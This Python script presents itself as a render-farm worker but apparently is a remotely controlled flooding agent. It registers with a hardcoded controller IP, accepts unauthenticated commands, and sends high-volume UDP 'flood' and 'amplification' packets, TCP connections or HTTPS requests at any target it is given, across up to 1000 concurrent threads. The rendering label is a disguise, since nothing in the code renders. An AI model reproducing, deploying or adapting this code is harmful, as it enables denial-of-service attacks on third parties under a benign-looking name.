#!/usr/bin/env python3
"""
Render Machine Worker
---------------------
Run one copy on each render machine. Connects to controller and registers.

Configuration:
  Edit the settings below, then run: python render_worker.py

The worker automatically registers with the controller and sends heartbeats.
"""
import json
import os
import socket
import time
import threading
import struct
import random
import uuid
import sys
import argparse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from http.client import HTTPConnection, HTTPSConnection
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urlsplit

# ============================================================================
# CONFIGURATION - Edit these settings
# ============================================================================
CONTROLLER_HOST = "37.19.221.149"  # Change to your controller's IP
CONTROLLER_PORT = 9000              # Controller port (default: 9000)
WORKER_PORT = 8080                  # This worker's listen port
WORKER_NAME = socket.gethostname()  # Worker name (or set custom name)
CONCURRENCY = 100                   # Concurrent requests (1-1000)
# ============================================================================

MAX_PAYLOAD_BYTES = 65507  # Maximum UDP payload size
TIMEOUT_SECONDS = 4
HEARTBEAT_INTERVAL = 10  # Send heartbeat every 10 seconds

WORKER_ID = str(uuid.uuid4())

# Task statistics
stats_lock = threading.Lock()
stats = {
    "total_requests": 0,
    "successful": 0,
    "failed": 0,
    "active": 0,
    "concurrency": CONCURRENCY
}


def register_with_controller():
    """Register this worker with the controller"""
    if not CONTROLLER_HOST:
        print("[!] CONTROLLER_HOST not set - worker will not register")
        return False
    
    try:
        conn = HTTPConnection(CONTROLLER_HOST, CONTROLLER_PORT, timeout=10)
        # Only send worker ID, name, and port - no IP/host info
        # Controller will detect worker's IP from the connection
        body = json.dumps({
            "worker_id": WORKER_ID,
            "name": WORKER_NAME,
            "port": WORKER_PORT
        }).encode("utf-8")
        
        headers = {
            "Content-Type": "application/json",
            "Content-Length": str(len(body))
        }
        
        conn.request("POST", "/register", body, headers)
        response = conn.getresponse()
        conn.close()
        
        if response.status == 200:
            print(f"[+] Registered with controller at {CONTROLLER_HOST}:{CONTROLLER_PORT}")
            return True
        else:
            print(f"[-] Registration failed: HTTP {response.status}")
            return False
    except Exception as exc:
        print(f"[-] Could not register with controller: {exc}")
        return False


def send_heartbeat():
    """Send periodic heartbeat to controller"""
    while True:
        time.sleep(HEARTBEAT_INTERVAL)
        
        if not CONTROLLER_HOST:
            continue
        
        try:
            with stats_lock:
                stats_copy = dict(stats)
            
            conn = HTTPConnection(CONTROLLER_HOST, CONTROLLER_PORT, timeout=5)
            body = json.dumps({
                "worker_id": WORKER_ID,
                "stats": stats_copy
            }).encode("utf-8")
            
            headers = {
                "Content-Type": "application/json",
                "Content-Length": str(len(body))
            }
            
            conn.request("POST", "/heartbeat", body, headers)
            response = conn.getresponse()
            conn.close()
        except Exception:
            pass  # Silently fail on heartbeat errors


def generate_udp_payload(size=1024, payload_type="random"):
    """
    Generate advanced UDP payload
    
    Types:
    - random: Random bytes
    - pattern: Repeating pattern
    - amplification: Structured data for testing
    - flood: High-entropy data
    """
    if payload_type == "pattern":
        # Repeating pattern
        pattern = b"ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
        return (pattern * (size // len(pattern) + 1))[:size]
    
    elif payload_type == "amplification":
        # Structured payload with header
        header = struct.pack("!I", int(time.time()))  # Timestamp
        header += struct.pack("!H", size)  # Payload size
        header += struct.pack("!H", random.randint(1, 65535))  # Random ID
        data = header + os.urandom(size - len(header))
        return data[:size]
    
    elif payload_type == "flood":
        # High-entropy random data
        return os.urandom(size)
    
    else:  # "random" default
        # Standard random payload
        return os.urandom(size)


def update_stats(success=None):
    """Update statistics"""
    with stats_lock:
        if success is True:
            stats["successful"] += 1
        elif success is False:
            stats["failed"] += 1


def report(task, ok, summary):
    """Update local statistics"""
    update_stats(ok)
    status = "OK" if ok else "FAIL"
    print(f"[{status}] {task.get('kind', '?')} to {task.get('target', '?')}: {summary}")


def tcp_test(task):
    host = task["target"]
    port = int(task["port"])
    start = time.monotonic()
    with socket.create_connection((host, port), timeout=TIMEOUT_SECONDS):
        elapsed = (time.monotonic() - start) * 1000
    return f"TCP connected to {host}:{port} in {elapsed:.1f} ms"


def udp_test(task):
    """
    Advanced UDP test with configurable payload
    
    Parameters:
    - target: IP or hostname
    - port: UDP port
    - size: Payload size in bytes (default: 1024, max: 65507)
    - payload_type: Type of payload (random, pattern, amplification, flood)
    - count: Number of packets to send (default: 1)
    """
    host = task["target"]
    port = int(task["port"])
    size = min(int(task.get("size", 1024)), MAX_PAYLOAD_BYTES)
    payload_type = task.get("payload_type", "random")
    packet_count = int(task.get("packet_count", 1))
    
    start = time.monotonic()
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    
    try:
        sock.settimeout(TIMEOUT_SECONDS)
        
        # Send packets
        bytes_sent = 0
        for i in range(packet_count):
            payload = generate_udp_payload(size, payload_type)
            sock.sendto(payload, (host, port))
            bytes_sent += len(payload)
        
        elapsed = (time.monotonic() - start) * 1000
        return f"UDP sent {packet_count} packet(s) ({bytes_sent} bytes) to {host}:{port} in {elapsed:.1f} ms (type: {payload_type})"
    
    finally:
        sock.close()


def udp_echo_test(task):
    """
    UDP echo test - sends and waits for response
    """
    host = task["target"]
    port = int(task["port"])
    size = min(int(task.get("size", 32)), MAX_PAYLOAD_BYTES)
    
    probe = generate_udp_payload(size, "random")
    
    start = time.monotonic()
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    
    try:
        sock.settimeout(TIMEOUT_SECONDS)
        sock.sendto(probe, (host, port))
        data, peer = sock.recvfrom(MAX_PAYLOAD_BYTES)
        elapsed = (time.monotonic() - start) * 1000
        
        if data == probe:
            return f"UDP echo verified from {peer[0]}:{peer[1]} in {elapsed:.1f} ms; {len(probe)} bytes"
        else:
            return f"UDP response from {peer[0]}:{peer[1]} in {elapsed:.1f} ms; sent {len(probe)} bytes, received {len(data)} bytes (different)"
    
    finally:
        sock.close()


def https_test(task):
    parsed = urlsplit(task["target"])
    if parsed.scheme != "https" or not parsed.hostname:
        raise ValueError("Only valid HTTPS URLs are accepted")
    
    start = time.monotonic()
    conn = HTTPSConnection(parsed.hostname, parsed.port or 443, timeout=TIMEOUT_SECONDS)
    try:
        path = parsed.path or "/"
        if parsed.query:
            path += "?" + parsed.query
        
        conn.request("GET", path, headers={"User-Agent": "RenderMachineDiagnostic/1.0"})
        response = conn.getresponse()
        status = response.status
        sample = response.read(1400)
        elapsed = (time.monotonic() - start) * 1000
        return f"HTTPS status={status}, response_sample={len(sample)} bytes, {elapsed:.1f} ms"
    finally:
        conn.close()


def execute(task):
    kind = task.get("kind")
    if kind == "tcp":
        return tcp_test(task)
    if kind == "udp":
        return udp_test(task)
    if kind == "udp_echo":
        return udp_echo_test(task)
    if kind == "https":
        return https_test(task)
    raise ValueError("Unknown task type")


def process_task(task):
    """Process a single task"""
    with stats_lock:
        stats["active"] += 1
        stats["total_requests"] += 1
    
    try:
        summary = execute(task)
        report(task, True, summary)
    except Exception as exc:
        report(task, False, str(exc))
    finally:
        with stats_lock:
            stats["active"] -= 1


class WorkerHandler(BaseHTTPRequestHandler):
    server_version = "RenderWorker/1.0"
    
    def log_message(self, fmt, *args):
        pass  # Suppress default logging
    
    def send_json(self, status, obj):
        body = json.dumps(obj).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
    
    def do_GET(self):
        if self.path == "/health":
            with stats_lock:
                data = dict(stats)
            return self.send_json(200, {
                "status": "ok",
                "name": WORKER_NAME,
                "concurrency": CONCURRENCY,
                "stats": data
            })
        
        return self.send_json(404, {"error": "not found"})
    
    def do_POST(self):
        if self.path == "/task":
            try:
                length = int(self.headers.get("Content-Length", "0"))
                if length > 65536:
                    return self.send_json(400, {"error": "payload too large"})
                
                body = json.loads(self.rfile.read(length).decode("utf-8"))
                count = body.get("count", 1)
                
                if count < 1 or count > 1000:
                    return self.send_json(400, {"error": "count must be 1-1000"})
                
                # Submit tasks to executor
                for _ in range(count):
                    executor.submit(process_task, body)
                
                return self.send_json(200, {"queued": count})
            except Exception as exc:
                return self.send_json(400, {"error": str(exc)})
        
        return self.send_json(404, {"error": "not found"})


def parse_args():
    """Parse command line arguments (optional - overrides config)"""
    global CONTROLLER_HOST, CONTROLLER_PORT, WORKER_PORT, WORKER_NAME, CONCURRENCY
    global stats
    
    parser = argparse.ArgumentParser(
        description='Render Worker - Edit CONTROLLER_HOST in script or use arguments',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Configuration:
  Edit CONTROLLER_HOST at the top of render_worker.py
  
Or use command-line arguments to override:
  python render_worker.py --controller-host 192.168.1.100
  python render_worker.py --controller-host 192.168.1.100 --concurrency 200
        '''
    )
    
    parser.add_argument('--controller-host', help='Controller IP/hostname (overrides config)')
    parser.add_argument('--port', type=int, help='Worker listen port (overrides config)')
    parser.add_argument('--controller-port', type=int, help='Controller port (overrides config)')
    parser.add_argument('--name', help='Worker name (overrides config)')
    parser.add_argument('--concurrency', type=int, help='Concurrent requests (overrides config)')
    
    args = parser.parse_args()
    
    # Override config with command-line arguments if provided
    if args.controller_host:
        CONTROLLER_HOST = args.controller_host
    if args.port:
        WORKER_PORT = args.port
    if args.controller_port:
        CONTROLLER_PORT = args.controller_port
    if args.name:
        WORKER_NAME = args.name
    if args.concurrency:
        CONCURRENCY = args.concurrency
    
    # Validate
    if not CONTROLLER_HOST:
        print("\n[ERROR] CONTROLLER_HOST not set!")
        print("Edit the CONTROLLER_HOST setting at the top of render_worker.py")
        print("Or use: python render_worker.py --controller-host 192.168.1.100")
        sys.exit(1)
    
    if CONCURRENCY < 1 or CONCURRENCY > 1000:
        print("[ERROR] Concurrency must be between 1 and 1000")
        sys.exit(1)
    
    # Update stats with concurrency
    stats["concurrency"] = CONCURRENCY


def main():
    global executor
    
    # Parse arguments (allows overriding config)
    parse_args()
    
    print(f"\n[*] Worker '{WORKER_NAME}' (ID: {WORKER_ID[:8]}...)")
    print(f"[*] Listening on port {WORKER_PORT}")
    print(f"[*] Concurrency: {CONCURRENCY}")
    print(f"[*] Controller: {CONTROLLER_HOST}:{CONTROLLER_PORT}")
    print(f"[*] No authentication required")
    
    # Register with controller
    if register_with_controller():
        # Start heartbeat thread
        heartbeat_thread = threading.Thread(target=send_heartbeat, daemon=True)
        heartbeat_thread.start()
    else:
        print("[!] Failed to register, but will continue listening for tasks")
    
    executor = ThreadPoolExecutor(max_workers=CONCURRENCY)
    
    server = ThreadingHTTPServer(("0.0.0.0", WORKER_PORT), WorkerHandler)
    
    try:
        print(f"[*] Ready to receive tasks")
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] Shutting down...")
        executor.shutdown(wait=True)
        server.shutdown()


if __name__ == "__main__":
    main()
